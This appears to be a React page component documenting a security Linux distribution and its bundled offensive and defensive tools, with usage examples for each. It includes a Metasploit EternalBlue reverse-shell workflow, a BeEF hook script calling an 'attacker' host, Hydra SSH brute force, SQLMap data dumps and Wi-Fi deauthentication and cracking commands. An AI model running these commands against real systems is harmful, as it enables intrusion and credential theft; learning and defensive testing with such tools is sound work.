import { useLocation } from 'react-router-dom';
import Navigation from '../components/Navigation';
import './Documentation.css';
import './PageTemplate.css'

import { Frame, Image, Wallpaper } from 'lucide-react';
import psychy1 from '../assets/wallpapers/demon-blood-art.png';
import psychy2 from '../assets/wallpapers/eclipse.png';
import psychy3 from '../assets/wallpapers/abstract.png';
import psychy4 from '../assets/wallpapers/razing-fire.png';
import psychy5 from '../assets/wallpapers/degle.png';
import { CiDesktop } from 'react-icons/ci';


const Documentation = () => {
    const location = useLocation();
    const path = location.pathname;

    // helper to download an image by URL (works for imported images)
    const handleDownload = (url, filename) => {
        // Create a temporary anchor element and trigger download
        const link = document.createElement('a');
        link.href = url;
        link.download = filename || '';
        // For some bundlers, imported images are module objects — ensure we use the resolved URL
        if (typeof link.href === 'object' && link.href.default) {
            link.href = link.href.default;
        }
        document.body.appendChild(link);
        link.click();
        document.body.removeChild(link);
    };

    const renderContent = () => {
        if (path.includes('/doc-pages')) {
            return (
                <div className="doc-content">
                    <h1>OS Documentation</h1>

                    <div className="doc-section">
                        <p> <strong>Psychy Linux</strong> is a free, <strong>advanced, multi-domain Linux distribution</strong> that merges the strengths of multiple specialized systems into one unified, secure, and performance-optimized environment.
                            It combines <strong>offensive security power, defensive monitoring, comprehensive privacy controls, forensic intelligence, high usability and system stability,</strong> and <strong>lightweight agility,</strong> while integrating robust <strong>software development, database management,</strong> and <strong>now intelligent voice assistant capabilities.</strong> <br />
                            Psychy Linux is purpose-built for cybersecurity professionals, forensic analysts, developers, system administrators, and researchers, providing a single platform for <strong>offense, defense, privacy, investigation, innovation, and productivity. </strong></p>

                        <h3>Core Vision</h3>
                        <p>“A unified Linux environment bridging cybersecurity, forensics, software engineering, data intelligence, and intelligent human-computer interaction.” <br />
                            Psychy Linux eliminates the fragmentation of multiple specialized systems by offering a <strong>comprehensive, modular, and adaptive environment</strong> that supports the entire digital lifecycle from <strong>threat discovery and mitigation to development, secure data management, and intelligent interaction.</strong></p>

                        <h3>Key Functional Domains</h3>
                        <ol>
                            <strong><li> Offensive Security (Red Team Operations) </li> </strong>
                            Psychy Linux delivers <strong> cutting-edge tools for ethical hacking, penetration testing, and exploit research.</strong><br />
                            <strong>Capabilities:</strong> <br />
                            <ul>
                                <li>Network reconnaissance and vulnerability scanning</li>
                                <li>Exploitation frameworks and post-exploitation analysis</li>
                                <li>Wireless, web application, and IoT security testing</li>
                                <li>Reverse engineering and malware dissection</li>
                            </ul>
                            <strong>Core Tools:</strong> Metasploit, Nmap, Burp Suite, Wireshark, Hydra, Nikto, Aircrack-ng, John the Ripper, SQLMap, BeEF<br />

                            <br /> <strong><li> Defensive Security (Blue Team & SOC Operations)</li></strong>
                            Psychy Linux strengthens organizational defense and <strong>incident response readiness.</strong> <br />
                            <strong>Capabilities:</strong> <br />
                            <ul> Intrusion detection/prevention (IDS/IPS) <br />
                                <li>Intrusion detection/prevention (IDS/IPS)</li>
                                <li>Network and endpoint monitoring</li>
                                <li>Threat intelligence and SIEM integration</li>
                                <li>Incident correlation and response automation</li>
                            </ul>
                            <strong>Core Tools:</strong> Wazuh, Suricata, Zeek, MISP, TheHive, Elastic Stack (ELK), OpenCTI  <br />


                            <br /> <strong><li> Digital Forensics and Incident Response (DFIR)</li> </strong>
                            Psychy Linux offers a <strong>forensically sound environment</strong> for data acquisition, evidence preservation, and analysis. <br />
                            <strong>Capabilities:</strong> <br />
                            <ul>
                                <li>Disk imaging and memory acquisition</li>
                                <li>File system and registry examination</li>
                                <li>Data carving and recovery</li>
                                <li>Timeline reconstruction and chain-of-custody reporting</li>
                            </ul>
                            <strong>Core Tools:</strong> Autopsy, Sleuth Kit, Volatility, Guymager, Plaso, Foremost, Bulk Extractor <br />


                            <br />  <strong> <li>Privacy, Anonymity, and Secure Communication</li> </strong>
                            Psychy Linux provides <strong>robust privacy and anonymity layers</strong>. <br />
                            <strong>Capabilities:</strong> <br />
                            <ul>
                                <li>Live amnesic sessions (no traces left on host)</li>
                                <li>Secure routing via Tor and VPN integration</li>
                                <li>Full disk and file-level encryption</li>
                                <li>Secure messaging, email encryption, and cryptographic key management</li>
                            </ul>
                            <strong>Core Tools:</strong> Tor Browser, OnionShare, VeraCrypt, KeePassXC, GnuPG, Thunderbird (with Enigmail), Electrum  <br />


                            <br />  <strong> <li>Stability, Compatibility, and Usability</li></strong>
                            Psychy Linux ensures <strong>smooth operation and long-term support</strong>. <br />
                            <strong>Features:</strong> <br />
                            <ul>
                                <li>Modern GNOME/KDE interface</li>
                                <li>Regular updates and package compatibility (APT, Snap, Flatpak)</li>
                                <li>Virtualization and cloud-ready (VMware, VirtualBox, Docker, WSL)</li>
                                <li>Adaptive resource management and modular components</li>
                            </ul>


                            <br />   <strong> <li>Software Development Environment</li></strong>
                            Psychy Linux integrates a <strong>complete software engineering suite</strong> supporting multiple languages, frameworks, and DevOps tools.  <br />
                            <strong>Capabilities:</strong> <br />
                            <ul>
                                <li>Support for Python, C/C++, Java, Go, Rust, JavaScript, and more</li>
                                <li>Integrated IDEs and text editors for coding and debugging</li>
                                <li>Version control, CI/CD pipelines, and deployment tools</li>
                                <li>Secure coding practices with static and dynamic analysis</li>
                            </ul>
                            <strong>Core Tools:</strong> <br />
                            <ul>
                                <li>IDEs: VS Code, PyCharm, Eclipse, IntelliJ, Geany</li>
                                <li>Build & CI/CD: Git, Jenkins, Docker, Kubernetes, Ansible</li>
                                <li>Testing: OWASP ZAP, SonarQube, Postman, JUnit, Selenium</li>
                                <li>Containerization & Cloud: Docker Compose, Podman, Terraform, AWS CLI</li>
                            </ul>


                            <br />  <strong> <li> Database Management and Data Security</li></strong>
                            Psychy Linux supports both <strong>relational and NoSQL databases,</strong> enabling secure data management and analytics.  <br />
                            <strong>Capabilities:</strong> <br />
                            <ul>
                                <li>Database installation, configuration, and optimization</li>
                                <li>Data encryption and secure backup mechanisms</li>
                                <li>SQL injection testing and database forensics</li>
                                <li>Real-time monitoring and performance tuning</li>
                            </ul>
                            <strong>Supported Databases:</strong> MySQL, PostgreSQL, MariaDB, SQLite, MongoDB, Redis, Cassandra, Elasticsearch <br />
                            <strong>Core Tools:</strong> phpMyAdmin, DBeaver, pgAdmin, Mongo Express, SQLMap <br />


                            <br />  <strong> <li> Integrated Intelligent Voice Assistant</li></strong>
                            Psychy Linux introduces a <strong>built-in voice assistant</strong> designed for both <strong>online and offline operation,</strong> improving productivity and accessibility. <br />
                            <strong>Capabilities:</strong> <br />
                            <ul>
                                <li> <strong>Online Mode:</strong> Web browsing, search queries, and real-time information retrieval (similar to advanced AI assistants like Gemini) </li>
                                <li><strong>Offline Mode:</strong> Launch and control applications, system commands, file management, and productivity tasks  </li>
                                <li><strong>Context Awareness:</strong> Understands user workflow and executes complex multi-step commands </li>
                                <li><strong>Custom Commands:</strong> Users can define macros and automated tasks for frequent operations </li>
                            </ul>
                            <strong>Purpose:</strong> Enhances user interaction with the system, enabling <strong>hands-free control, faster workflow,</strong> and <strong>seamless integration with development, security, and forensic tasks.  </strong><br />
                        </ol>
                        <h3>System Architecture</h3>
                        <p>Psychy Linux adopts a <strong>modular layered design:</strong></p>

                        <table>
                            <thead>
                                <tr>
                                    <th>Layer</th>
                                    <th>Functionality</th>
                                </tr>
                            </thead>
                            <tbody>
                                <tr>
                                    <td>Core Layer</td>
                                    <td>Security-hardened Linux kernel</td>
                                </tr>
                                <tr>
                                    <td>Security Layer</td>
                                    <td>Offensive & defensive toolkits, IDS/IPS, firewalls</td>
                                </tr>
                                <tr>
                                    <td>Privacy Layer</td>
                                    <td>Tor, VPN, Encryption, Secure Boot</td>
                                </tr>
                                <tr>
                                    <td>Development Layer</td>
                                    <td>Programming environments, build systems, DevOps</td>
                                </tr>
                                <tr>
                                    <td>Database Layer</td>
                                    <td>RDBMS/NoSQL engines, monitoring tools</td>
                                </tr>
                                <tr>
                                    <td>Forensic Layer</td>
                                    <td>Evidence acquisition, analysis, reporting</td>
                                </tr>
                                <tr>
                                    <td>Assistant Layer</td>
                                    <td>Integrated voice assistant (online & offline)</td>
                                </tr>
                                <tr>
                                    <td>User Interface Layer</td>
                                    <td>Custom GNOME/KDE desktop with dashboards</td>
                                </tr>
                            </tbody>
                        </table>

                        <h3>Target Audience</h3>
                        <ul>
                            <li>Cybersecurity Professionals (Red & Blue Teams)</li>
                            <li>Digital Forensics and Incident Response Experts</li>
                            <li>Software Developers & DevOps Engineers</li>
                            <li>Database Administrators and Data Analysts</li>
                            <li>Researchers, Students, and Ethical Hackers</li>
                        </ul>

                        <h3>Unique Advantages</h3>
                        <ul>
                            <li>Unified Platform for <strong>Offense, Defense, Development, Forensics, and Intelligent Assistance</strong></li>
                            <li>Dual Operation Modes: <strong>Stealth</strong> and <strong>Persistent</strong></li>
                            <li>Integrated Privacy Framework (Tor + VPN + Encryption)</li>
                            <li>Full Development Stack with Secure DevOps Tools</li>
                            <li>Enterprise-Grade Database Support</li>
                            <li>Modular, Scalable, and Cloud-Ready Architecture</li>
                            <li>Voice Assistant for <strong>Online and Offline Productivity</strong></li>
                        </ul>
                    </div>

                </div>
            );
        } else if (path.includes('/tools-doc')) {

            return (
                <div className="doc-content">
                    <h1>Tools Documentation</h1>
                    {/* <p className="intro">Comprehensive documentation for all the penetration testing tools included in Psychy Linux.</p> */}

                    <div className="doc-section">

                        <h2>Offensive Tools</h2>

                        <h3>Metasploit</h3>
                        <p> <strong>Description: </strong> Exploitation &amp; post‑exploitation framework for red‑team / pentesting.  <br />
                            <strong>Official / project URL:</strong> <a href="https://www.metasploit.com">https://www.metasploit.com/</a> <br />
                            <strong>Install / source (non‑GitHub):</strong> Official Rapid7 installer. On Debian you typically use the Rapid7 installer which places files under /opt. <br />
                            <strong>Common usage / commands / examples: </strong> <br />
                            Start console: msfconsole  <br />
                            exploit workflow: <br />
                            Msfconsole <br />
                            search ms17_010 <br />
                            use exploit/windows/smb/ms17_010_eternalblue <br />
                            set RHOSTS 10.0.0.5 <br />
                            set LHOST 10.0.0.10 <br />
                            set PAYLOAD windows/x64/meterpreter/reverse_tcp <br />
                            exploit <br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            System (installer from Rapid7): /opt/metasploit-framework/ (app files) <br />
                            Binaries/wrappers: /usr/bin/msfconsole (or /opt/metasploit-framework/msfconsole) <br />
                            Data / modules: /opt/metasploit-framework/modules/ <br />
                            User config / workspace: ~/.msf4/ <br />
                            Logs / db (if using postgres): /var/lib/postgresql/ (db files)
                        </p>

                        <h3>Burp Suite</h3>
                        <p> <strong>Description: </strong> Web application security proxy & testing platform (Community & Pro). <br />
                            <strong>Official / project URL:</strong> <a href="https://portswigger.net/burp">https://portswigger.net/burp</a> <br />
                            <strong>Install / source (non‑GitHub):</strong>Download installer/JAR from PortSwigger site. (Notusually provided as a Debian package).<br />
                            <strong>Common usage / commands / examples: </strong> <br />
                            Start Burp (GUI): java -jar burpsuite_community.jar (or use vendor installer to cr<br />
                            desktop menu entry)<br />
                            Configure browser proxy to 127.0.0.1:8080, intercept requests, send to Repeat<br />
                            Intruder / Scanner.<br />
                            <strong>Typical location (installer / manual):</strong> <br />
                            Application files (when installed system‑wide or by user): /opt/burpsuite/ or ~/burp/ <br />
                            Jar (user install): ~/Downloads/burpsuite_community.jar <br />
                            Config / project: ~/.BurpSuite/ or ~/burpsuite_projects/
                        </p>

                        <h3>OWASP ZAP</h3>
                        <p> <strong>Description: </strong> Open‑source web application scanner and proxy (headless and GUI modes).  <br />
                            <strong>Official / project URL:</strong> <a href="https://www.zaproxy.org">https://www.zaproxy.org/</a>  <br />
                            <strong>Install / source (non‑GitHub):</strong>Download from OWASP ZAP site; packages available in some repos (apt install zaproxy on repositories that include it). <br />
                            <strong>Common usage / commands / examples: </strong>  <br />
                            GUI: run zap (desktop launcher) <br />
                            Headless: zap.sh -daemon -port 8090 -config api.key=changeme <br />
                            Use proxy at 127.0.0.1:8080 for browser. <br />
                            <strong>Typical location (Debian / package / installer):</strong>  <br />
                            Package install: /usr/share/zaproxy/ (app files) <br />
                            Binary/wrapper: /usr/bin/zap or /usr/bin/zaproxy <br />
                            User data / sessions: ~/.ZAP/ or ~/.ZAP_Database/
                        </p>

                        <h3>BeEF (Browser Exploitation Framework)</h3>
                        <p> <strong>Description:</strong> Browser hooking framework for client‑side attack modules and browser-based
                            testing.​  <br />
                            <strong>Official / project URL:</strong> <a href="https://beefproject.com/​"> https://beefproject.com/ </a>    <br />
                            <strong>Install / source (non‑GitHub):</strong> Installers/packaged versions are available on distro repos
                            (check your distribution); vendor docs available on the project site. (Often bundled in
                            pentest distros.)​   <br />
                            <strong>Common usage / commands / examples:​ </strong> <br />
                            Start server (example): run beef or ./beef from installed dir (depends on packaging)  <br />
                            Hook a browser by embedding: &lt; script src="http://attacker:3000/hook.js" &gt;  &lt;/script&gt;  <br />
                            Open UI: http://localhost:3000/ui/panel (default credentials vary; change immediately)  <br />
                            <strong>Typical locations (packaged or manual):  </strong> <br />
                            App directory: /usr/share/beef/ or /opt/beef/   <br />
                            Binary/launcher: /usr/bin/beef or beef script in app dir   <br />
                            Config: /etc/beef/ (if packaged) or config.yaml inside app dir</p>

                        <h3>THC Hydra</h3>
                        <p> <strong>Description: </strong>Parallelized login brute‑force tool for many network protocols (SSH, FTP, HTTP‑auth, etc.).  <br />
                            <strong>Official / project URL:</strong> <a href="http://www.thc.org/thc-hydra/">http://www.thc.org/thc-hydra/</a>  <br />
                            <strong>Install / source (non‑GitHub):</strong> apt install hydra (Debian package) or vendor tarball. <br />
                            <strong>Common usage / commands / examples: </strong>  <br />
                            SSH brute force:  hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.100 -t 4 <br />
                            FTP (username list & password list): hydra -L users.txt -P pass.txt ftp://10.0.0.2 <br />
                            Useful flags: -t (tasks), -s (port), -vV (verbose). <br />
                            <strong>Typical location (Debian / package / installer):</strong>  <br />
                            Binary: /usr/bin/hydra <br />
                            Man page: /usr/share/man/man1/hydra.1.gz <br />
                            Wordlists (if installed on system): /usr/share/wordlists/ (not packaged with hydra)
                        </p>

                        <h3>Nikto</h3>
                        <p> <strong>Description: </strong>Web server scanner that checks for thousands of potentially dangerous files, misconfigurations and common server problems.  <br />
                            <strong>Official / project URL:</strong> <a href="https://cirt.net/nikto/">https://cirt.net/nikto/</a>  <br />
                            <strong>Install / source (non‑GitHub):</strong> Some distributions provide a nikto package (apt install nikto on repos that include it); otherwise download from the project site. <br />
                            <strong>Common usage / commands / examples: </strong>  <br />
                            Basic scan: <br />
                            perl /usr/bin/nikto.pl -h http://example.com <br />
                            Specify port: -p 8080 ; tune tests: -Tuning ; output options exist (-o output.txt). <br />
                            <strong>Typical location (Debian / package / installer):</strong>  <br />
                            Script: /usr/bin/nikto.pl or /usr/share/nikto/nikto.pl <br />
                            Databases/plugins: /usr/share/nikto/ <br />
                            Config (if packaged): /etc/nikto/
                        </p>

                        <h3>SQLMap</h3>
                        <p> <strong>Description: </strong>Automated scanner for discovering and exploiting SQL injection flaws and taking over DB servers.  <br />
                            <strong>Official / project URL:</strong> <a href="https://sqlmap.org/">https://sqlmap.org/</a>  <br />
                            <strong>Install / source (non‑GitHub):</strong> apt install sqlmap (if available in your repo) or download package/tarball from project site. <br />
                            <strong>Common usage / commands / examples: </strong>  <br />
                            Enumerate DBs: sqlmap -u "http://target/?id=1" --dbs <br />
                            Dump table: sqlmap -u "http://target/?id=1" -D mydb -T users --dump <br />
                            Use a raw request file: -r request.txt <br />
                            <strong>Typical location (Debian / package / installer):</strong>  <br />
                            Binary/script: /usr/bin/sqlmap or /usr/share/sqlmap/ <br />
                            Data / tamper scripts: /usr/share/sqlmap/tamper/ <br />
                        </p>

                        <h3>Aircrack‑ng</h3>
                        <p>
                            <strong>Description:</strong> Suite of tools for Wi‑Fi monitoring, packet capture, injection, and WEP/WPA cracking. <br />
                            <strong>Official / project URL:</strong> <a href="https://www.aircrack-ng.org/">https://www.aircrack-ng.org/</a> <br />
                            <strong>Install / source (non‑GitHub):</strong> apt install aircrack-ng or package from aircrack-ng site. <br />
                            <strong>Common usage / commands / examples (typical workflow):</strong> <br />
                            Put interface into monitor mode: sudo airmon-ng start wlan0 <br />
                            Capture traffic: sudo airodump-ng wlan0mon -w capture <br />
                            Deauthenticate client (to capture handshake): sudo aireplay-ng --deauth 10 -a BSSID wlan0mon <br />
                            Crack handshake: aircrack-ng -w wordlist.txt -b BSSID capture.cap <br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            Binaries: /usr/sbin/aircrack-ng, /usr/sbin/airodump-ng, /usr/sbin/aireplay-ng (sometimes /usr/bin/) <br />
                            Data / docs: /usr/share/aircrack-ng/
                        </p>

                        <h3>John the Ripper</h3>
                        <p>
                            <strong>Description:</strong> Powerful offline password hash cracker and auditing tool (community/jumbo versions available). <br />
                            <strong>Official / project URL:</strong> <a href="https://www.openwall.com/john/">https://www.openwall.com/john/</a> <br />
                            <strong>Install / source (non‑GitHub):</strong> apt install john (Debian package) — or vendor tarballs for jumbo builds. <br />
                            <strong>Common usage / commands / examples:</strong> <br />
                            Simple run (autodetect): john hashes.txt <br />
                            Wordlist mode: john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt <br />
                            Show cracked passwords: john --show hashes.txt <br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            Binary: /usr/sbin/john or /usr/bin/john <br />
                            Shared files / configs: /usr/share/john/ (wordlist support, formats) <br />
                            User results: ~/.john/ or output files in working directory
                        </p>

                    </div>
                    <div className="doc-section">

                        <h2>Network / Packet / Wireless</h2>

                        <h3>Wireshark / TShark</h3>
                        <p>
                            <strong>Description:</strong> Packet capture and interactive protocol analysis. Wireshark is the GUI; TShark is the command-line equivalent for capture and processing. <br />
                            <strong>Official / project URL:</strong> <a href="https://www.wireshark.org/">https://www.wireshark.org/</a> <br />
                            <strong>Install / source (non‑GitHub):</strong> apt install wireshark (Debian packages) or download installers from the Wireshark website. Many distros package Wireshark/TShark and
                            provide distro-specific docs.<br />
                            <strong>Common usage / commands / examples:</strong> <br />
                            Capture to file: sudo tshark -i eth0 -w /var/tmp/capture.pcap <br />
                            Read/print capture (TShark): tshark -r /var/tmp/capture.pcap <br />
                            Filter by protocol & address (display filter): http && ip.addr==192.168.1.10 <br />
                            Export HTTP requests: tshark -r capture.pcap -Y "http.request" -w http_requests.pcap <br />
                            List available interfaces: tshark -D <br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            Binaries: /usr/bin/wireshark, /usr/bin/tshark <br />
                            Shared data: /usr/share/wireshark/ <br />
                            Plugins / dissectors: /usr/lib/x86_64-linux-gnu/wireshark/plugins/ <br />
                            Man pages: /usr/share/man/man1/wireshark.1.gz, /usr/share/man/man1/tshark.1.gz <br />
                            Example captures/docs: /usr/share/doc/wireshark/
                        </p>

                        <h3>Zeek (formerly Bro)</h3>
                        <p> <strong>Description:</strong>Passive network security monitoring engine that analyzes traffic and produces rich protocol logs (conn, http, dns, ssl, etc.) used in NSM/SOC pipelines.  <br />
                            <strong>Official / project URL:</strong> <a href="https://zeek.org/">https://zeek.org/</a>  <br />
                            <strong>Install / source (non‑GitHub):</strong> Use Debian packages if available (e.g., from distro repos or Zeek project packages) or follow the official installers on zeek.org. Many deployments use prebuilt packages or vendor-supplied installers for production. <br />
                            <strong>Common usage / commands / examples: </strong>  <br />
                            Run Zeek on an interface (live): sudo zeek -i eth0 local.zeek <br />
                            Analyze a pcap: zeek -r capture.pcap <br />
                            Use zeekctl to deploy/manage (packaged installs): <br />
                            sudo zeekctl deploy <br />
                            sudo zeekctl status <br />
                            Typical output/logs produced (in logs directory): conn.log, http.log, dns.log, ssl.log, weird.log. <br />
                            <strong>Typical location (Debian / package / installer):</strong>  <br />
                            Binary: /usr/bin/zeek or /usr/sbin/zeek (packaging dependent) <br />
                            Site scripts & core scripts: /usr/share/zeek/ or /opt/zeek/share/zeek/ <br />
                            Config / local scripts: /etc/zeek/ or /opt/zeek/etc/ <br />
                            Logs (runtime): /var/log/zeek/ or /usr/local/zeek/logs/ depending on install and zeekctl config
                        </p>

                        <h3>Suricata</h3>
                        <p><strong>Description:</strong>High-performance IDS/IPS/Network Security Monitoring engine with signature/rule support; outputs JSON (eve.json) for SIEM integration.  <br />
                            <strong>Official / project URL:</strong> <a href="https://suricata.io/">https://suricata.io/</a>  <br />
                            <strong>Install / source (non‑GitHub):</strong> apt install suricata (Debian packages or official packages from the Suricata project). The project offers packages and repositories for up-to-date releases. <br />
                            <strong>Common usage / commands / examples: </strong>  <br />
                            Run Suricata on interface (live IDS mode): sudo suricata -c /etc/suricata/suricata.yaml -i eth0 <br />
                            Test configuration: sudo suricata -T -c /etc/suricata/suricata.yaml <br />
                            Scan a pcap file: suricata -r capture.pcap -c /etc/suricata/suricata.yaml <br />
                            Typical outputs: /var/log/suricata/eve.json, /var/log/suricata/fast.log, /var/log/suricata/stats.log. <br />
                            <strong>Typical location (Debian / package / installer):</strong>  <br />
                            Binary: /usr/bin/suricata or /usr/sbin/suricata <br />
                            Config: /etc/suricata/suricata.yaml <br />
                            Rules: /etc/suricata/rules/ or /usr/share/suricata/rules/ <br />
                            Logs: /var/log/suricata/ (eve.json, fast.log, etc.) <br />
                            Runtime files / PID: /var/run/suricata/ (service-managed)
                        </p>

                        <h3>Aircrack-ng</h3>
                        <p><strong>Description:</strong> Wi-Fi auditing suite for putting interfaces in monitor mode, capturing 802.11 traffic, packet injection, and WEP/WPA handshake cracking. <br />
                            <strong>Official / project URL:</strong> <a href="https://www.aircrack-ng.org/">https://www.aircrack-ng.org/</a>  <br />
                            <strong>Install / source (non-GitHub):</strong> apt install aircrack-ng (Debian packages) or vendor packages from the Aircrack-ng site; commonly included in pentest distros. <br />
                            <strong>Common usage / commands / examples: </strong>  <br />
                            Start monitor mode: sudo airmon-ng start wlan0 <br />
                            Capture networks/clients: sudo airodump-ng wlan0mon -w /var/tmp/wifi_capture <br />
                            Deauthenticate a client to force handshake: sudo aireplay-ng --deauth 10 -a BSSID wlan0mon <br />
                            Crack WPA/WPA2 handshake: aircrack-ng -w /usr/share/wordlists/rockyou.txt -b  /var/tmp/wifi_capture-01.cap <br />
                            Stop monitor mode: sudo airmon-ng stop wlan0mon <br />
                            <strong>Typical location (Debian / package / installer):</strong>  <br />
                            Binaries: /usr/sbin/aircrack-ng, /usr/sbin/airodump-ng, /usr/sbin/aireplay-ng, /usr/sbin/airmon-ng (may appear in /usr/bin/ on some distros) <br />
                            Docs/examples: /usr/share/doc/aircrack-ng/ <br />
                            Additional tool files: /usr/share/aircrack-ng
                        </p>
                        <h3>Nmap</h3>
                        <p>
                            <strong>Description:</strong> Network discovery, port scanning, service/version detection and OS fingerprinting. <br />
                            <strong>Official / project URL:</strong> <a href="https://nmap.org/">https://nmap.org/</a> <br />
                            <strong>Install / source (non‑GitHub):</strong> apt install nmap (Debian package, or downloads from nmap.org) <br />
                            <strong>Common usage / commands / examples:</strong> <br />
                            SYN scan: nmap -sS 10.0.0.0/24 <br />
                            Version & scripts: nmap -sV -sC -p 1-65535 example.com <br />
                            Aggressive scan: nmap -A example.com <br />
                            Save outputs: nmap -oN out.txt -oX out.xml example.com <br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            Binary: /usr/bin/nmap <br />
                            Ncat: /usr/bin/ncat (if installed) <br />
                            Nmap scripts: /usr/share/nmap/scripts/ <br />
                            Data / docs: /usr/share/nmap/ <br />
                            Man pages: /usr/share/man/
                        </p>

                    </div>

                    <div className="doc-section">

                        <h2>Web / API / App Testing</h2>
                        <h3>Postman</h3>
                        <p> <strong>Description:</strong>GUI application for designing, testing, and documenting HTTP APIs. Includes features for request building, collections, environments, automated test scripts, mock servers, monitors, and collaboration. For CI/CD and automation use the CLI runner Newman (npm package). <br />
                            <strong>Official / project URL:</strong> <a href="https://www.postman.com/">https://www.postman.com/</a> <br />
                            <strong>Install / source (non‑GitHub):</strong> <br />
                            Official Linux .deb package: Download from Postman website and install with dpkg
                            -i postman-&lt;version&gt;deb.​<br />
                            Snap package: snap install postman (if snap is available).<br />
                            Flatpak:Available via Flathub (optional).<br />
                            Newman (CLI runner):npm install -g newman(requires Node.js/npm).<br />
                            <strong>Common usage / commands / examples: </strong> <br />
                            Start the GUI:<br />
                            postman   # if installed via vendor package or snap<br />
                            # or, if installed under /opt/Postman:<br />
                            /opt/Postman/Postman<br />
                            Import/Export collections (GUI): File → Import / Export → select collection.json or v2/v2.1 format.<br />
                            Run a collection in GUI: open collection → Run → configure environment/iterations → Run.<br />
                            Use Newman (CLI) to run collections:<br />
                            # Run a collection<br />
                            newman run ./collections/my-collection.json -e ./environments/prod.postman_environment.json<br />
                            # Use reporters and export results<br />
                            newman run collection.json -r cli,junit --reporter-junit-export results.xml<br />
                            #Data-driven testing<br />
                            newman run collection.json -d users.csv<br />
                            # Run collection with iterations and set environment variable<br />
                            newman run collection.json -n 5 --env-var "baseUrl=https://api.example.com"<br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            A. Vendor .deb installer<br />
                            ○ Application files: /opt/Postman/<br />
                            ○ Main executable: /opt/Postman/Postman<br />
                            ○ Desktop entry: /usr/share/applications/Postman.desktop<br />
                            ○ Icon: /usr/share/icons/hicolor/<size />/apps/postman.png<br />
                            ○ User config/workspaces: ~/.config/Postman/ or ~/.postman/<br />
                            B. Snap install<br />
                            ○ Snap mountpoint: /snap/postman/current/ (binary accessible as postman)<br />
                            ○ User data/config: ~/snap/postman/current/.config/Postman/ or ~/snap/postman/<revision />/<br />
                            ○ Desktop entry: /var/lib/snapd/desktop/applications/<br />
                            C.Newman (npm global)<br />
                            ○ Binary: /usr/local/bin/newman (or wherever npm installs global bins)<br />
                            ○ Node modules: /usr/lib/node_modules/newman/ or /usr/local/lib/node_modules/newman/<br />
                            <strong>Tips / notes for documentation:</strong> <br />
                            ●​ Assume install method in doc (e.g., “Paths below assume installation using the official .deb on Debian/Ubuntu — snap and npm installs differ”). <br />
                            ●​ Include short Newman/CI example and typical reporters (cli, junit, html via newman-reporter-html) for copy/paste usage. <br />
                            ●​ Troubleshooting tips: permission issues when saving collections, syncing workspaces requiring sign-in, Newman version mismatches with Postman collection schema (use collection v2.1 for best compatibility).  <br />
                            ●​ Legal/operational reminder: use test accounts and non-production endpoints when <br />
                            running automated tests that change data.
                        </p>
                    </div>

                    <div className="doc-section">
                        <h2>Intrusion Detection / SIEM / Threat Intel / IR</h2>
                        <h3>Wazuh</h3>
                        <p>
                            <strong>Description:</strong> Protect workloads in on-premises, cloud, and containerized environments by detecting and responding to threats. <br />
                            <strong>Official / project URL:</strong> <a href="https://wazuh.com/">https://wazuh.com/</a> <br />
                            <strong>Install / source (non‑GitHub):</strong> <br />
                            # Download the installation assistant  <br />
                            curl -sO https://packages.wazuh.com/4.13/wazuh-install.sh <br />
                            # Make it executable  <br />
                            sudo chmod +x ./wazuh-install.sh  <br />
                            # Run it, installing all components  <br />
                            sudo bash ./wazuh-install.sh -a <br />
                            <strong>Common usage / commands / examples:</strong> <br />
                            Check manager status: systemctl status wazuh-manager <br />
                            Install from source: Run ./install.sh after downloading and decompressing the source archive. <br />
                            View data: Access the Wazuh web dashboard at http://localhost:5601 for visualization and analysis. <br />
                            <strong>Typical location (Debian / package / installer):</strong> <br />
                            Wazuh manager configuration: /var/ossec/etc/ossec.conf <br />
                            Wazuh indexer configuration: /etc/wazuh-indexer/opensearch.yml <br />
                            Wazuh dashboard configuration: /etc/wazuh-dashboard/opensearch_dashboards.yml
                        </p>

                        <h3>Suricata</h3>
                        <p> <strong>Description: </strong> Network security monitoring tool functioning as both an Intrusion Detection System (IDS) and an Intrusion Prevention System (IPS). <br />
                            <strong>Official / project URL:</strong> <a href="https://suricata.io/">https://suricata.io/</a>  <br />
                            <strong>Install / source (non‑GitHub):</strong> sudo apt install suricata <br />
                            <strong>Common usage / commands / examples: </strong>  <br />
                            Install on Ubuntu: sudo apt install suricata -y <br />
                            Update rules: sudo suricata-update <br />
                            Start service: sudo systemctl start suricata <br />
                            Configuration file: /etc/suricata/suricata.yaml <br />
                            <strong>Typical location (Debian / package / installer):</strong>  <br />
                            Main configuration: /etc/suricata/suricata.yaml <br />
                            Rules directory: /etc/suricata/rules/ <br />
                            Log directory: /var/log/suricata/
                        </p>

                        <h3>Zeek</h3>
                        <p><strong>Description:</strong>  Analyzes network traffic to detect threats and anomalies. Generates detailed logs of network activity and provides a scripting language for customization—used for threat hunting, investigations, and performance analysis.  <br />
                            <strong>Official / project URL:</strong> <a href="https://docs.zeek.org/">https://docs.zeek.org/</a>   <br />
                            <strong>Install / source (non‑GitHub):</strong> sudo apt install zeek  <br />
                            <strong>Common usage / commands / examples: </strong>   <br />
                            Run Zeek (Quick Start): zeek -i eth0  <br />
                            Run Zeek (Production): Use zeekctl to manage a cluster.  <br />
                            Test configuration: zeekctl check  <br />
                            Logs generated automatically (e.g., conn.log, http.log).  <br />
                            <strong>Typical location (Debian / package / installer):</strong>   <br />
                            Installation prefix: /usr/local/zeek/  <br />
                            Configuration: /usr/local/zeek/etc/  <br />
                            Logs: /usr/local/zeek/logs/ <br />
                            Scripts: /usr/local/zeek/share/zeek/site/
                        </p>
                        <h3>MISP</h3>
                        <p> <strong>Description:</strong> Used to collect, store, share, and correlate information about cybersecurity threats.
                            Helps organizations detect, prevent, and respond to cyber attacks through structured threat intelligence. <br />
                            <strong>Official / project URL:</strong> <a href="https://www.misp-project.org/">https://www.misp-project.org/</a>  <br />
                            <strong>Install / source (non‑GitHub):</strong> sudo apt install misp <br />
                            <strong>Common usage / commands / examples: </strong>  <br />
                            Create/manage events via web interface or API. <br />
                            Integrate with external tools using REST API or modules. <br />
